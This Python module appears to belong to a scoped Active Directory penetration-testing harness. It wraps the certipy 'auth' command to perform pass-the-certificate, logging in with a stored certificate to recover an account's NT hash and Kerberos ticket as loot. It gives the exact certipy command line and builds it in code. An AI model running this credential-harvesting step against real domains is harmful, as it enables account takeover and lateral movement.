"""Pass-the-certificate: authenticate with a certificate the depot holds and take what it gives.

The Hacker Recipes `ad/movement/certificates/pass-the-certificate`: a certificate and its private
key log in over PKINIT, and the Kerberos answer carries the account's NT hash (UnPAC-the-hash) and a
ticket-granting ticket. certipy does it in one command:

    certipy auth -pfx <file> -dc-ip <dc> [-username <user>] [-domain <domain>]

The harness mints certificates in three places -- shadowcred, the ADCS exploits, and a relayed ESC8
-- and until now only the first two used them, inside their own run. A certificate in the depot
opened nothing: no tool took one. This tool does. It is what makes a relayed ESC8 certificate, or a
certificate kept from an earlier run, into a login.

THE CERTIFICATE IS THE SECRET. It rides the request as `certificate_b64` (the depot item's value,
revealed at run time), is written by the runner into the job's workspace, and the workspace is
shredded when the job ends. It is never in the argument vector unmasked and never on a plan. What
the run recovers -- the NT hash and the ticket-granting ticket -- comes back on the job for the
depot, as with every other tool.

A certificate protected by a password is not supported here: the password would be a second depot
secret, and a plan reveals one.

INTERFACES are `tools/certipy.py`'s, already read off the installed certipy: build_auth_argv and
parse_auth_outcome ("Got hash for '<upn>': <lm>:<nt>", "Wrote credential cache to '<path>'"). Neither
has been compared with a real certificate authority's answers.
"""

from __future__ import annotations

import ipaddress
import re

from pydantic import BaseModel, ConfigDict, field_validator

from ..policy.scope import ActionClass

# An authentication with something already held: the same class as any other login that reads.
ACTION_CLASS = ActionClass.auth_traverse

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
PFX_NAME = "login.pfx"   # where the runner puts the certificate inside the job's workspace


class CertLoginRequest(BaseModel):
    """A runnable `certipy auth`: the certificate (base64 of the PFX, the secret), the DC, and
    optionally the identity to authenticate as (read from the certificate when left out)."""

    model_config = ConfigDict(extra="forbid")

    dc_ip: str                 # -dc-ip: the policy target
    certificate_b64: str       # the PFX, base64-encoded: KEY MATERIAL, never logged
    domain: str | None = None  # -domain: when the certificate does not carry it
    username: str | None = None  # -username: when the certificate has no UPN (a key credential's has not)

    @field_validator("dc_ip")
    @classmethod
    def _dc_ip(cls, value: str) -> str:
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("certificate_b64")
    @classmethod
    def _certificate(cls, value: str) -> str:
        value = value.strip()
        if len(value) < 32 or not re.fullmatch(r"[A-Za-z0-9+/=]+", value):
            raise ValueError("the certificate must be the base64 text of a .pfx file")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _USERNAME.match(value):
            raise ValueError("username: a sAMAccountName or user@domain, no spaces or control characters")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS


class CertLoginSpec(BaseModel):
    """The persistable part: everything but the certificate. Names a depot item of kind certificate;
    the engine reveals it at run time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    dc_ip: str
    certificate_id: str
    domain: str | None = None
    username: str | None = None

    _dc_ip = field_validator("dc_ip")(CertLoginRequest._dc_ip.__func__)
    _domain = field_validator("domain")(CertLoginRequest._domain.__func__)
    _username = field_validator("username")(CertLoginRequest._username.__func__)

    @field_validator("certificate_id")
    @classmethod
    def _certificate(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("certificate_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, certificate_b64: str) -> CertLoginRequest:
        return CertLoginRequest(dc_ip=self.dc_ip, certificate_b64=certificate_b64,
                                domain=self.domain, username=self.username)


def build_argv(req: CertLoginRequest, *, pfx_path: str = PFX_NAME) -> list[str]:
    """The exact argument vector for one `certipy auth`. The certificate is a file in the job's
    workspace, not an argument; nothing to mask."""
    argv = ["certipy", "auth", "-pfx", pfx_path, "-dc-ip", req.dc_ip]
    if req.username:
        argv += ["-username", req.username]
    if req.domain:
        argv += ["-domain", req.domain]
    for arg in argv:
        if arg not in {pfx_path, req.username} and not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: CertLoginRequest) -> str:
    """The command line for the operator: the certificate named as the depot item it is."""
    return " ".join(build_argv(req)).replace(f"-pfx {PFX_NAME}", "-pfx <certificate from the depot>")
